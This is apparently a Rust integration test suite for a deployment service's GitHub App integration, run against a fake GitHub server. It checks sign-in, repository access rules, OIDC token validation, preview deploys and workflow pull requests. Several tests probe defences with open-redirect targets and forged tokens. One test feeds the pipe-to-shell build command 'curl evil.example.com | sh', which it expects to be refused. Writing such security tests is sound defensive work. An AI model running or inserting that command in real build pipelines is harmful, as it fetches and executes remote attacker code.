//! Deploying from GitHub, against a GitHub made up here.

use std::collections::HashMap;
use std::sync::{Arc, Mutex};

use api::github::Hub;
use api::state::AppState;
use api::users::model::CreateUser;
use axum::body::{Body, Bytes};
use axum::extract::State;
use axum::http::{HeaderMap, Method, Request, StatusCode, Uri};
use axum::response::{IntoResponse, Response};
use axum::{Json, Router};
use base64::prelude::{Engine, BASE64_STANDARD, BASE64_URL_SAFE_NO_PAD as URL};
use chrono::Utc;
use http_body_util::BodyExt;
use ring::signature::{RsaKeyPair, RSA_PKCS1_SHA256};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use store::blob::FsStore;
use store::bucket::Bucket;
use tower::ServiceExt;

const PW: &str = "correct horse battery";
/// A key made for these tests, and used for nothing else.
const PEM: &str = include_str!("support/github-app.pem");
const FILE: &str = "/repos/me/shop/contents/.github/workflows/deploy-";

/// What GitHub has: the repository `me/shop` (id 7), which the App can reach
/// and `ada` can push to, and `you/public`, which anyone can see.
#[derive(Default)]
struct Hubs {
    /// The challenge of the last sign-in.
    challenge: String,
    /// The App isn't installed on it any more.
    gone: bool,
    /// By branch and path.
    files: HashMap<(String, String), String>,
    branches: Vec<String>,
    pulls: Vec<Value>,
    /// What an installation's token was asked for.
    asked: Value,
    keys_read: usize,
}

type Fake = Arc<Mutex<Hubs>>;

fn pair() -> RsaKeyPair {
    let der: String = PEM.lines().filter(|l| !l.starts_with("-----")).collect();
    RsaKeyPair::from_der(&BASE64_STANDARD.decode(der).unwrap()).unwrap()
}

fn query(url: &str, key: &str) -> String {
    url.split(['?', '&']).find_map(|kv| kv.strip_prefix(&format!("{key}="))).unwrap_or_default().to_string()
}

/// GitHub: its pages, its API and its keys, all at one address.
async fn github(State(f): State<Fake>, method: Method, uri: Uri, headers: HeaderMap, body: Bytes) -> Response {
    let mut f = f.lock().unwrap();
    let body: Value = serde_json::from_slice(&body).unwrap_or_default();
    let auth = headers.get("authorization").map(|a| a.to_str().unwrap().trim_start_matches("Bearer ").to_string()).unwrap_or_default();
    let ok = |v: Value| (StatusCode::OK, Json(v)).into_response();
    let no = |s: u16| (StatusCode::from_u16(s).unwrap(), Json(json!({ "message": "no" }))).into_response();
    let (path, q) = (uri.path().to_string(), uri.to_string());
    let (as_app, as_ada, as_bot) = (auth.split('.').count() == 3, auth == "ada", auth == "bot");
    let repo = |id: i64, name: &str, push: bool| json!({ "id": id, "full_name": name, "private": push, "default_branch": "main", "permissions": { "push": push } });
    match (method.as_str(), path.as_str()) {
        ("POST", "/app-manifests/c0de/conversions") => ok(json!({ "id": 12, "slug": "dod-test", "name": "dod test", "client_id": "me", "client_secret": "hush", "pem": PEM, "webhook_secret": null })),
        ("POST", "/login/oauth/access_token") => {
            let proven = f.challenge == URL.encode(Sha256::digest(body["code_verifier"].as_str().unwrap()));
            match proven && body["client_secret"] == "hush" && body["code"] == "ada" {
                true => ok(json!({ "access_token": "ada", "expires_in": 28800 })),
                false => ok(json!({ "error": "bad_verification_code" })),
            }
        }
        ("GET", "/.well-known/jwks") => {
            f.keys_read += 1;
            let c = ring::rsa::PublicKeyComponents::<Vec<u8>>::from(pair().public());
            ok(json!({ "keys": [{ "kid": "k", "kty": "RSA", "alg": "RS256", "n": URL.encode(c.n), "e": URL.encode(c.e) }] }))
        }
        ("GET", "/user") if as_ada => ok(json!({ "login": "ada" })),
        ("GET", "/user/installations") if as_ada => ok(json!({ "installations": [{ "id": 3, "suspended_at": null }] })),
        ("GET", "/user/installations/3/repositories") if as_ada => ok(json!({ "repositories": [repo(7, "me/shop", true), repo(9, "me/read-only", false)] })),
        ("GET", "/repos/me/shop") if as_ada => ok(repo(7, "me/shop", true)),
        ("GET", "/repos/you/public") if as_ada => ok(repo(8, "you/public", false)),
        ("GET", "/repos/me/elsewhere") if as_ada => ok(repo(10, "me/elsewhere", true)),
        ("GET", "/repos/me/shop/branches/main") if as_ada => ok(json!({ "name": "main" })),
        ("GET", "/repos/me/shop/installation") if as_app && !f.gone => ok(json!({ "id": 3, "suspended_at": null })),
        ("POST", "/app/installations/3/access_tokens") if as_app => {
            f.asked = body;
            ok(json!({ "token": "bot" }))
        }
        ("GET", "/repos/me/shop/git/ref/heads/main") if as_bot => ok(json!({ "object": { "sha": "5ha" } })),
        ("POST", "/repos/me/shop/git/refs") if as_bot => {
            let branch = body["ref"].as_str().unwrap().trim_start_matches("refs/heads/").to_string();
            if f.branches.contains(&branch) {
                return no(422);
            }
            f.branches.push(branch);
            ok(json!({}))
        }
        ("PATCH", p) if as_bot && p.starts_with("/repos/me/shop/git/refs/heads/dod/") => ok(json!({})),
        ("GET", "/repos/me/shop/pulls") if as_bot => ok(Value::Array(f.pulls.clone())),
        ("POST", "/repos/me/shop/pulls") if as_bot => {
            let url = format!("https://github.com/me/shop/pull/{}", f.pulls.len() + 1);
            f.pulls.push(json!({ "html_url": url, "title": body["title"], "head": body["head"], "base": body["base"] }));
            ok(json!({ "html_url": url }))
        }
        (m, p) if as_bot && p.starts_with("/repos/me/shop/contents/") => {
            let file = p.trim_start_matches("/repos/me/shop/contents/").to_string();
            if m == "PUT" {
                let text = String::from_utf8(BASE64_STANDARD.decode(body["content"].as_str().unwrap()).unwrap()).unwrap();
                f.files.insert((body["branch"].as_str().unwrap().into(), file), text);
                return ok(json!({}));
            }
            match f.files.get(&(query(&q, "ref"), file)) {
                Some(text) => ok(json!({ "sha": "f11e", "content": BASE64_STANDARD.encode(text) })),
                None => no(404),
            }
        }
        _ => no(404),
    }
}

/// Cookies of a browser, or a token.
type Jar = HashMap<String, String>;

struct Site {
    router: Router,
    state: AppState,
    db: sea_orm::DatabaseConnection,
    hub: Fake,
    at: String,
    _dir: tempfile::TempDir,
}

struct Reply {
    status: StatusCode,
    location: String,
    cookies: Jar,
    body: Value,
}

async fn site_at(url: &str) -> Site {
    let hub = Fake::default();
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = format!("http://{}", listener.local_addr().unwrap());
    let fake = Router::new().fallback(github).with_state(hub.clone());
    tokio::spawn(async move { axum::serve(listener, fake).await.unwrap() });
    let dir = tempfile::tempdir().unwrap();
    let bucket = Bucket::new(Arc::new(FsStore::open(&dir.path().join("bucket")).unwrap()));
    let db = api::db::open("sqlite::memory:").await.unwrap();
    let master = api::secrets::crypto::MasterKey::from_hex(&"5e".repeat(32)).unwrap();
    let mut state = AppState::new(db.clone(), bucket, master, dir.path().to_path_buf(), 1 << 20, url, None);
    state.github = state.github.with_hub(Hub { site: at.clone(), api: at.clone(), issuer: at.clone() });
    Site { router: api::app::router(state.clone()), state, db, hub, at, _dir: dir }
}

async fn site() -> Site {
    site_at("http://deploy.test").await
}

impl Site {
    async fn send(&self, method: Method, path: &str, jar: &Jar, body: Value) -> Reply {
        let cookies = jar.iter().map(|(k, v)| format!("{k}={v}")).collect::<Vec<_>>().join("; ");
        let mut req = Request::builder().method(method).uri(path).header("cookie", cookies).header("x-dod-console", "1").header("content-type", "application/json");
        if let Some(t) = jar.get("token") {
            req = req.header("authorization", format!("Bearer {t}"));
        }
        let r = self.router.clone().oneshot(req.body(Body::from(body.to_string())).unwrap()).await.unwrap();
        let set = r.headers().get_all("set-cookie").iter().map(|c| c.to_str().unwrap().split(';').next().unwrap().split_once('=').unwrap());
        let cookies = set.filter(|(_, v)| !v.is_empty()).map(|(k, v)| (k.to_string(), v.to_string())).collect();
        let (status, location) = (r.status(), r.headers().get("location").map(|l| l.to_str().unwrap().to_string()).unwrap_or_default());
        let bytes = r.into_body().collect().await.unwrap().to_bytes();
        Reply { status, location, cookies, body: serde_json::from_slice(&bytes).unwrap_or(Value::Null) }
    }

    async fn get(&self, path: &str, jar: &Jar) -> Reply {
        self.send(Method::GET, path, jar, Value::Null).await
    }

    async fn post(&self, path: &str, jar: &Jar, body: Value) -> Reply {
        self.send(Method::POST, path, jar, body).await
    }

    /// An account with a password, signed in.
    async fn account(&self, email: &str, admin: bool) -> Jar {
        let made = self.state.users.create(None, CreateUser { email: email.into(), admin }).await.unwrap();
        let code = made.setup_url.split("code=").nth(1).unwrap().to_string();
        self.post(&format!("/v1/invites/{code}"), &Jar::new(), json!({ "password": PW })).await.cookies
    }

    /// Makes the GitHub App, as the admin `jar` is.
    async fn make_app(&self, jar: &Jar) {
        let r = self.post("/v1/github/app", jar, json!({ "next": "/console/apps/shop/settings" })).await;
        assert_eq!(r.status, StatusCode::OK, "{}", r.body);
        let back = format!("/oauth/github-app/made?code=c0de&state={}", query(r.body["url"].as_str().unwrap(), "state"));
        assert_eq!(self.get(&back, &both(jar, &r.cookies)).await.location, "/console/apps/shop/settings");
    }

    /// Signs in as ada at GitHub.
    async fn at_github(&self, jar: &Jar) {
        let r = self.post("/v1/github/sign-in", jar, json!({ "next": "/console" })).await;
        let url = r.body["url"].as_str().unwrap();
        self.hub.lock().unwrap().challenge = query(url, "code_challenge");
        let back = format!("/oauth/github-app/back?code=ada&state={}", query(url, "state"));
        assert_eq!(self.get(&back, &both(jar, &r.cookies)).await.location, "/console");
    }

    async fn upload(&self, team: &str, jar: &Jar) -> String {
        let data = b"\x7fELFone".to_vec();
        let sha: String = Sha256::digest(&data).iter().map(|b| format!("{b:02x}")).collect();
        let req = Request::builder().method(Method::PUT).uri(format!("/v1/teams/{team}/builds/{sha}?dart=3.10.4&target=linux-x64"));
        let req = req.header("authorization", format!("Bearer {}", jar["token"])).header("content-type", "application/octet-stream");
        let r = self.router.clone().oneshot(req.body(Body::from(data)).unwrap()).await.unwrap();
        assert_eq!(r.status(), StatusCode::OK);
        sha
    }

    /// What GitHub tells a run of `me/shop` about itself, with `more`.
    fn identity(&self, more: Value) -> String {
        let now = Utc::now().timestamp();
        let mut claims = json!({ "iss": self.at, "aud": "http://deploy.test", "iat": now, "nbf": now, "exp": now + 300, "repository": "me/shop",
            "repository_id": "7", "ref": "refs/heads/main", "event_name": "push", "actor": "ada" });
        claims.as_object_mut().unwrap().extend(more.as_object().unwrap().clone());
        let text = format!("{}.{}", URL.encode(json!({ "alg": "RS256", "kid": "k" }).to_string()), URL.encode(claims.to_string()));
        let (key, mut signature) = (pair(), vec![0; 256]);
        key.sign(&RSA_PKCS1_SHA256, &ring::rand::SystemRandom::new(), text.as_bytes(), &mut signature).unwrap();
        format!("{text}.{}", URL.encode(signature))
    }

    async fn run(&self, more: Value, app: Option<&str>) -> Reply {
        self.post("/v1/github/token", &Jar::new(), json!({ "token": self.identity(more), "app": app })).await
    }
}

fn both(a: &Jar, b: &Jar) -> Jar {
    a.iter().chain(b).map(|(k, v)| (k.clone(), v.clone())).collect()
}

fn token(r: &Reply) -> Jar {
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    Jar::from([("token".to_string(), r.body["token"].as_str().unwrap().to_string())])
}

/// A site with its App, and someone signed in here and at GitHub.
async fn ready() -> (Site, Jar) {
    let s = site().await;
    let admin = s.account("admin@example.com", true).await;
    s.make_app(&admin).await;
    let ada = s.account("ada@example.com", false).await;
    s.at_github(&ada).await;
    (s, ada)
}

async fn import(s: &Site, jar: &Jar, name: &str) -> String {
    let r = s.post("/v1/github/apps", jar, json!({ "name": name, "repo": "me/shop" })).await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.body);
    r.body["app"].as_str().unwrap().to_string()
}

#[tokio::test]
async fn an_admin_makes_the_app_once() {
    let s = site().await;
    let admin = s.account("admin@example.com", true).await;
    let ada = s.account("ada@example.com", false).await;
    let status = s.get("/v1/github", &ada).await.body;
    assert_eq!(status, json!({ "app": null, "signed_in_as": null, "local_only": false }));
    assert_eq!(s.post("/v1/github/app", &ada, json!({})).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.post("/v1/github/sign-in", &ada, json!({})).await.status, StatusCode::CONFLICT, "there's none yet");
    assert_eq!(s.post("/v1/github/app", &admin, json!({ "organization": "a/b" })).await.status, StatusCode::BAD_REQUEST);

    let r = s.post("/v1/github/app", &admin, json!({ "organization": "acme", "next": "//evil.example.com" })).await;
    let url = r.body["url"].as_str().unwrap();
    assert!(url.starts_with(&format!("{}/organizations/acme/settings/apps/new?state=", s.at)), "{url}");
    let manifest: Value = serde_json::from_str(r.body["manifest"].as_str().unwrap()).unwrap();
    assert_eq!(manifest["redirect_url"], "http://deploy.test/oauth/github-app/made");
    let back = format!("/oauth/github-app/made?code=c0de&state={}", query(url, "state"));
    // Another browser, or someone else in this one.
    assert_eq!(s.get(&back, &admin).await.location, "/console?github=failed");
    assert_eq!(s.get(&back, &both(&ada, &r.cookies)).await.location, "/console?github=failed");
    assert_eq!(s.get(&back, &both(&admin, &r.cookies)).await.location, "/console?github=failed", "only once");
    assert_eq!(s.get("/v1/github", &admin).await.body["app"], Value::Null);
    let r = s.post("/v1/github/app", &admin, json!({ "next": "//evil.example.com" })).await;
    let back = format!("/oauth/github-app/made?code=c0de&state={}", query(r.body["url"].as_str().unwrap(), "state"));
    assert_eq!(s.get(&back, &both(&admin, &r.cookies)).await.location, "/", "and not on to another site");

    let app = s.get("/v1/github", &ada).await.body["app"].clone();
    assert_eq!(app, json!({ "name": "dod test", "url": format!("{}/apps/dod-test", s.at), "install_url": format!("{}/apps/dod-test/installations/new", s.at) }));
    assert_eq!(s.post("/v1/github/app", &admin, json!({})).await.status, StatusCode::CONFLICT);
    // Its keys aren't kept as they are.
    let kept = api::settings::get(&s.db, "github_app").await.unwrap().unwrap();
    assert!(!kept.contains("hush") && !String::from_utf8_lossy(&BASE64_STANDARD.decode(&kept).unwrap()).contains("hush"));

    assert_eq!(s.send(Method::DELETE, "/v1/github/app", &ada, Value::Null).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.send(Method::DELETE, "/v1/github/app", &admin, Value::Null).await.status, StatusCode::NO_CONTENT);
    assert_eq!(s.get("/v1/github", &ada).await.body["app"], Value::Null);
    // Back from giving it repositories: only to a page here.
    assert_eq!(s.get("/oauth/github-app/installed?installation_id=3&state=%2Fconsole%2Fapps", &Jar::new()).await.location, "/console/apps");
    assert_eq!(s.get("/oauth/github-app/installed?state=https%3A%2F%2Fevil.example.com", &Jar::new()).await.location, "/");
}

#[tokio::test]
async fn only_someone_who_can_push_connects_a_repository() {
    let (s, ada) = ready().await;
    assert_eq!(s.get("/v1/github", &ada).await.body["signed_in_as"], "ada");
    let repos = s.get("/v1/github/repos", &ada).await.body;
    assert_eq!(repos, json!([{ "repo": "me/shop", "private": true, "default_branch": "main" }]));

    let id = import(&s, &ada, "shop").await;
    let path = format!("/v1/apps/{id}/github");
    let c = s.get("/v1/apps/shop/github", &ada).await.body["connected"].clone();
    assert_eq!((c["repo"].as_str(), c["branch"].as_str(), c["by"].as_str()), (Some("me/shop"), Some("main"), Some("ada@example.com")));
    assert_eq!((c["previews"].as_bool(), c["used_at"].clone()), (Some(true), Value::Null));
    assert_eq!(s.post("/v1/github/apps", &ada, json!({ "name": "shop", "repo": "me/shop" })).await.status, StatusCode::CONFLICT);

    let connect = |jar: Jar, body: Value| {
        let (s, path) = (&s, &path);
        async move { s.send(Method::PUT, path, &jar, body).await }
    };
    for (body, status) in [
        (json!({ "repo": "you/public" }), StatusCode::FORBIDDEN),
        (json!({ "repo": "me/secret" }), StatusCode::FORBIDDEN),
        (json!({ "repo": "me/elsewhere" }), StatusCode::CONFLICT),
        (json!({ "repo": "me/shop/../x" }), StatusCode::BAD_REQUEST),
        (json!({ "repo": "me/shop", "branch": "nope" }), StatusCode::BAD_REQUEST),
        (json!({ "repo": "me/shop", "branch": "a\"]" }), StatusCode::BAD_REQUEST),
        (json!({ "repo": "me/shop", "path": "../x" }), StatusCode::BAD_REQUEST),
    ] {
        let r = connect(ada.clone(), body.clone()).await;
        assert_eq!(r.status, status, "{body}: {}", r.body);
    }
    let r = connect(ada.clone(), json!({ "repo": "me/shop", "path": "apps/server/", "previews": false })).await;
    assert_eq!((r.status, r.body["connected"]["path"].as_str()), (StatusCode::OK, Some("apps/server")), "{}", r.body);

    // Someone else has their own GitHub account, and no say in this app
    let eve = s.account("eve@example.com", false).await;
    assert_eq!(s.get("/v1/github/repos", &eve).await.status, StatusCode::CONFLICT);
    assert_eq!(connect(eve.clone(), json!({ "repo": "me/shop" })).await.status, StatusCode::NOT_FOUND);
    assert_eq!(s.get(&path, &eve).await.status, StatusCode::NOT_FOUND);
    // A narrower token than signing in can't hand the app to a repository
    let narrow = s.post("/v1/tokens", &ada, json!({ "name": "ci", "scopes": "apps:read apps:deploy" })).await;
    assert_eq!(narrow.status, StatusCode::CREATED, "{}", narrow.body);
    let narrow = Jar::from([("token".to_string(), narrow.body["token"].as_str().unwrap().to_string())]);
    assert_eq!(connect(narrow, json!({ "repo": "me/shop" })).await.status, StatusCode::FORBIDDEN);

    let r = s.send(Method::PATCH, &path, &ada, json!({ "branch": "release/1", "previews": true })).await;
    let c = &r.body["connected"];
    assert_eq!((c["branch"].as_str(), c["path"].as_str(), c["previews"].as_bool()), (Some("release/1"), Some("apps/server"), Some(true)), "{}", r.body);
    assert_eq!(s.send(Method::DELETE, &path, &ada, Value::Null).await.status, StatusCode::NO_CONTENT);
    assert_eq!(s.get(&path, &ada).await.body, json!({ "connected": null }));
    assert_eq!(s.send(Method::PATCH, &path, &ada, json!({})).await.status, StatusCode::NOT_FOUND);
}

#[tokio::test]
async fn a_push_deploys_the_app() {
    let (s, ada) = ready().await;
    let id = import(&s, &ada, "shop").await;
    let r = s.run(json!({}), None).await;
    assert_eq!((r.body["app"].as_str(), r.body["previews_only"].as_bool()), (Some(id.as_str()), Some(false)), "{}", r.body);
    let run = token(&r);
    let build = s.upload("ada", &run).await;
    let d = s.post(&format!("/v1/apps/{id}/deploys"), &run, json!({ "build": build })).await;
    assert_eq!(d.status, StatusCode::CREATED, "{}", d.body);
    // For that app and for deploying only
    assert_eq!(s.post("/v1/apps/other/deploys", &run, json!({ "build": build })).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.send(Method::DELETE, &format!("/v1/apps/{id}/github"), &ada, Value::Null).await.status, StatusCode::NO_CONTENT);
    assert_eq!(s.get("/v1/me", &run).await.status, StatusCode::UNAUTHORIZED, "disconnected");
    assert_eq!(s.run(json!({}), None).await.status, StatusCode::FORBIDDEN);
}

#[tokio::test]
async fn a_pull_request_deploys_previews_only() {
    let (s, ada) = ready().await;
    let id = import(&s, &ada, "shop").await;
    let main = token(&s.run(json!({}), None).await);
    let build = s.upload("ada", &main).await;
    let deploys = format!("/v1/apps/{id}/deploys");
    assert_eq!(s.post(&deploys, &main, json!({ "build": build })).await.status, StatusCode::CREATED);

    let pull = json!({ "event_name": "pull_request", "ref": "refs/pull/7/merge" });
    let r = s.run(pull.clone(), Some("shop")).await;
    assert_eq!(r.body["previews_only"], true);
    let run = token(&r);
    s.upload("ada", &run).await;
    let r = s.post(&deploys, &run, json!({ "build": build })).await;
    assert_eq!(r.status, StatusCode::FORBIDDEN);
    assert!(r.body["error"].as_str().unwrap().contains("only deploy previews"), "{}", r.body);
    let previews = format!("/v1/apps/{id}/previews");
    let shared = s.post(&previews, &run, json!({ "build": build, "preview": "pr-7", "shared_data": true })).await;
    assert_eq!(shared.status, StatusCode::FORBIDDEN, "{}", shared.body);
    let p = s.post(&previews, &run, json!({ "build": build, "preview": "pr-7" })).await;
    assert_eq!(p.status, StatusCode::CREATED, "{}", p.body);
    assert_eq!(s.post(&format!("{previews}/pr-7/promote"), &run, json!({})).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.send(Method::DELETE, &format!("/v1/apps/{id}"), &run, Value::Null).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.send(Method::DELETE, &format!("{previews}/pr-7"), &run, Value::Null).await.status, StatusCode::NO_CONTENT);

    // With previews off there's nothing for it to do
    s.send(Method::PATCH, &format!("/v1/apps/{id}/github"), &ada, json!({ "previews": false })).await;
    assert_eq!(s.run(pull, None).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.run(json!({}), None).await.status, StatusCode::OK);
}

#[tokio::test]
async fn a_run_that_is_not_what_it_says_gets_nothing() {
    let (s, ada) = ready().await;
    import(&s, &ada, "shop").await;
    let now = Utc::now().timestamp();
    for (why, more) in [
        ("another repository, whatever its name", json!({ "repository_id": "8" })),
        ("for another server", json!({ "aud": "https://other.example.com" })),
        ("from someone else", json!({ "iss": "https://evil.example.com" })),
        ("over", json!({ "exp": now - 120 })),
        ("for what anyone may send", json!({ "event_name": "pull_request_target" })),
    ] {
        let r = s.run(more, None).await;
        assert_eq!(r.status, StatusCode::FORBIDDEN, "{why}: {}", r.body);
    }
    assert_eq!(s.run(json!({ "aud": "http://deploy.test/" }), None).await.status, StatusCode::OK);
    assert_eq!(s.run(json!({}), Some("blog")).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.post("/v1/github/token", &Jar::new(), json!({ "token": "junk" })).await.status, StatusCode::FORBIDDEN);
    assert_eq!(s.hub.lock().unwrap().keys_read, 1, "GitHub's keys are kept");

    // Two apps in one repository: it says which
    let blog = import(&s, &ada, "blog").await;
    assert_eq!(s.run(json!({}), None).await.status, StatusCode::CONFLICT);
    assert_eq!(s.run(json!({}), Some("blog")).await.body["app"], blog);
    assert_eq!(s.run(json!({}), Some(&blog)).await.body["app"], blog);

    // Runs' tokens aren't in anyone's list, and end
    let mine = s.get("/v1/tokens", &ada).await.body;
    assert!(!mine.to_string().contains("GitHub me/shop"), "{mine}");

    s.hub.lock().unwrap().gone = true;
    let r = s.run(json!({}), Some("shop")).await;
    assert_eq!(r.status, StatusCode::CONFLICT, "the App can't reach it any more: {}", r.body);
}

#[tokio::test]
async fn opens_one_pull_request_with_the_workflow() {
    let (s, ada) = ready().await;
    let id = import(&s, &ada, "shop").await;
    let main = |f: &str| ("main".to_string(), f.to_string());
    s.hub.lock().unwrap().files.insert(main("pubspec.yaml"), "name: shop\n".into());
    let ask = format!("/v1/apps/{id}/github/pull-request");
    let r = s.post(&ask, &ada, Value::Null).await;
    assert_eq!((r.status, r.body["url"].as_str()), (StatusCode::OK, Some("https://github.com/me/shop/pull/1")), "{}", r.body);
    let file = format!("{FILE}{id}.yml").trim_start_matches("/repos/me/shop/contents/").to_string();
    let branch = format!("dod/deploy-{id}");
    let text = {
        let f = s.hub.lock().unwrap();
        assert_eq!(f.asked["repository_ids"], json!([7]), "a token for that repository only");
        assert_eq!((f.pulls[0]["head"].as_str(), f.pulls[0]["base"].as_str()), (Some(branch.as_str()), Some("main")));
        f.files[&(branch.clone(), file.clone())].clone()
    };
    assert!(text.contains("setup-dart") && text.contains("api: \"http://deploy.test\"") && text.contains(&format!("name: \"{id}\"")), "{text}");
    assert_eq!(s.get(&format!("/v1/apps/{id}/github"), &ada).await.body["connected"]["pull_request"], "https://github.com/me/shop/pull/1");

    // Asked again after a change, it's the same one, brought up to date
    s.send(Method::PATCH, &format!("/v1/apps/{id}/github"), &ada, json!({ "previews": false })).await;
    assert_eq!(s.post(&ask, &ada, Value::Null).await.body["url"], "https://github.com/me/shop/pull/1");
    {
        let mut f = s.hub.lock().unwrap();
        assert_eq!(f.pulls.len(), 1);
        let new = f.files[&(branch, file.clone())].clone();
        assert!(!new.contains("pull_request:"), "{new}");
        // Merged
        f.files.insert(main(&file), new);
        f.pulls.clear();
    }
    assert_eq!(s.post(&ask, &ada, Value::Null).await.body, json!({ "url": null }));
    // Changed once more, with the old branch still there
    s.send(Method::PATCH, &format!("/v1/apps/{id}/github"), &ada, json!({ "previews": true })).await;
    let r = s.post(&ask, &ada, Value::Null).await;
    assert_eq!(r.status, StatusCode::OK, "{}", r.body);
    assert_eq!(s.hub.lock().unwrap().pulls[0]["title"], "Change how shop is deployed to Dart on Demand");
}

#[tokio::test]
async fn the_workflow_runs_the_build_command() {
    let (s, ada) = ready().await;
    let body = json!({ "name": "shop", "repo": "me/shop", "build": " npm ci\r\nnpm run build\n" });
    let r = s.post("/v1/github/apps", &ada, body).await;
    assert_eq!(r.status, StatusCode::CREATED, "{}", r.body);
    let id = r.body["app"].as_str().unwrap();
    let path = format!("/v1/apps/{id}/github");
    assert_eq!(s.get(&path, &ada).await.body["connected"]["build"], "npm ci\nnpm run build");
    assert_eq!(s.post(&format!("{path}/pull-request"), &ada, Value::Null).await.status, StatusCode::OK);
    let file = (format!("dod/deploy-{id}"), format!(".github/workflows/deploy-{id}.yml"));
    let text = s.hub.lock().unwrap().files[&file].clone();
    assert!(text.contains("        run: |\n          npm ci\n          npm run build\n"), "{text}");
    assert_eq!(s.send(Method::PATCH, &path, &ada, json!({ "build": "a\u{1b}b" })).await.status, StatusCode::BAD_REQUEST);

    // It runs in the repository, so a teammate who GitHub doesn't know can't
    // choose it. The rest they can change
    let eve = s.account("eve@example.com", false).await;
    let r = s.post("/v1/teams/ada/members", &ada, json!({ "email": "eve@example.com" })).await;
    assert!(r.status.is_success(), "{}", r.body);
    assert_eq!(s.post("/v1/team-invitations/ada", &eve, Value::Null).await.status, StatusCode::OK);
    for build in ["curl evil.example.com | sh", ""] {
        let r = s.send(Method::PATCH, &path, &eve, json!({ "build": build })).await;
        assert_eq!(r.status, StatusCode::CONFLICT, "{}", r.body);
    }
    let r = s.send(Method::PATCH, &path, &eve, json!({ "previews": false, "build": "npm ci\nnpm run build" })).await;
    assert_eq!((r.status, r.body["connected"]["previews"].as_bool()), (StatusCode::OK, Some(false)), "{}", r.body);

    let r = s.send(Method::PATCH, &path, &ada, json!({ "build": "" })).await;
    assert_eq!((r.status, r.body["connected"]["build"].as_str()), (StatusCode::OK, Some("")), "{}", r.body);
}

#[tokio::test]
async fn a_server_github_cannot_reach_says_so() {
    let s = site_at("http://localhost:8080").await;
    let admin = s.account("admin@example.com", true).await;
    s.make_app(&admin).await;
    assert_eq!(s.get("/v1/github", &admin).await.body["local_only"], true);
    s.at_github(&admin).await;
    let id = import(&s, &admin, "shop").await;
    let r = s.post(&format!("/v1/apps/{id}/github/pull-request"), &admin, Value::Null).await;
    assert_eq!(r.status, StatusCode::CONFLICT);
    assert!(r.body["error"].as_str().unwrap().contains("can't reach this server"), "{}", r.body);
}
